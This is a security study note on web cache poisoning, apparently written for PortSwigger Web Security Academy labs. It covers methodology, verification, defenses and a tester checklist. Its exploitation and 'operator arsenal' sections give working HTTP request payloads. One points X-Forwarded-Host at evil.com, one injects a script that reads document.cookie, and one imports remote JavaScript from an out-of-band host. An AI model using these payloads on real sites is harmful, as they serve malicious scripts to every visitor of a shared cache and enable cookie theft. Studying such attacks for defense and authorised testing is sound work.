# ☠️ Web Cache Poisoning
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** A cache stores a response keyed on part of the request, while an **unkeyed** input you control influences that response — so your payload gets served to everyone.
>
> **FLOW:** FIND UNKEYED INPUT → MAKE IT ALTER THE RESPONSE → GET IT CACHED → VICTIMS SERVED THE POISON
>
> **PRIMARY CHECKS:** reflected `X-Forwarded-Host`/`X-Forwarded-Scheme` · cache headers · cache buster
>
> **GOAL:** Mass-distribute XSS, redirects, or JS injection via the shared cache.

---

## 🎯 OBJECTIVE

Caches decide "same request = same response" using a **cache key** (usually method + path + some headers). If an input that *isn't* in the key still changes the response, you can poison the cached copy so every later visitor gets your version. One request → everyone attacked. (Not to be confused with [[🎣 Web-Cache-Deception]], which *leaks* data rather than injecting it.)

---

# 🔎 01 — METHODOLOGY

> [!CHECK]
> 1. Identify **unkeyed inputs** — headers the response reflects but the cache ignores (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Host`, odd params). Burp **Param Miner** finds these.
> 2. Prove the input changes the response.
> 3. Prove the response is **cacheable and cached** — watch `Cache-Control`, `Age`, `X-Cache: hit/miss`.
> 4. Use a unique **cache buster** while testing so you don't poison real users.

---

# 💥 02 — EXPLOITATION

## Classic — reflected `X-Forwarded-Host`
> [!WHEN]
> The page builds an absolute resource URL from `X-Forwarded-Host`.
```http
GET /?cb=123 HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
```
If the response now loads `https://evil.com/script.js` **and** gets cached, every visitor runs your JS.

## Reflected input → stored XSS
```http
GET /en?cb=1 HTTP/1.1
Host: target.com
X-Forwarded-Host: a."><script>alert(document.cookie)</script>
```

## Cache-key flaws / fat GET / parameter cloaking
```text
- Unkeyed query params that affect output
- "Fat GET": a GET with a body the back-end reads but the key ignores
- Parameter cloaking: utm_content=x;callback=alert(1)
- Cache key normalization quirks (case, trailing chars)
```

## Chaining
```text
X-Forwarded-Scheme: http → forces a redirect that gets cached (open-redirect poisoning)
DOM cache poisoning: poison a cached JSON/config the client JS trusts
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> After sending the poison without a cache buster (or once the buster is cached), a **fresh request from a clean session** returns your payload, and `X-Cache: hit` / rising `Age` confirms it's served from cache — not just reflected to you.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Key on all influential inputs | Or strip them before the back-end |
| Don't reflect unkeyed headers | Especially `X-Forwarded-*` into output |
| Mark dynamic responses no-store | Keep user-influenced content out of shared caches |
| Normalize cache keys carefully | Avoid cloaking/fat-GET ambiguities |

---

# ⚡ 05 — QUICK REFERENCE

| Step | Action |
|---|---|
| Find unkeyed input | Param Miner; test `X-Forwarded-Host`/`-Scheme` |
| Confirm reflection | payload appears in response body/links |
| Confirm cached | `X-Cache: hit`, `Age`, cacheable `Cache-Control` |
| Stay safe | unique `?cb=` buster while testing |
| Payload | host→evil JS, or `"><script>` into reflected header |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Unkeyed-but-influential input is the whole bug.** Find a header/param the cache ignores but the response honours, make it inject, then prove the poisoned copy is **served from cache to a clean client** (`X-Cache: hit`, `Age`). Always use a cache buster during testing so you don't DoS/poison real users. `X-Forwarded-Host` reflected into resource URLs is the canonical case.

---

# 🧰 OPERATOR ARSENAL

### Find unkeyed inputs
```text
Burp Param Miner → "Guess headers" / "Guess params" on a cacheable page.
Classic unkeyed headers: X-Forwarded-Host, X-Forwarded-Scheme, X-Host,
  X-Forwarded-For, X-Original-URL, User-Agent (sometimes).
```
### Poison + confirm (always use a cache buster while testing)
```http
GET /?cb=RANDOM HTTP/1.1
Host: target.com
X-Forwarded-Host: a."><script>import('//oast.site/x.js')</script>
```
```text
Response headers to watch:  X-Cache: miss→hit   Age: rising   Cache-Control: public
Confirm from a CLEAN session that the poisoned copy is served.
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Found an unkeyed input that changes the response (Param Miner)
> - [ ] Confirmed response is cacheable AND cached (`X-Cache`, `Age`)
> - [ ] Used a unique cache buster to avoid poisoning real users
> - [ ] Landed payload (XSS/redirect/JS) and verified served from cache to a clean client

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
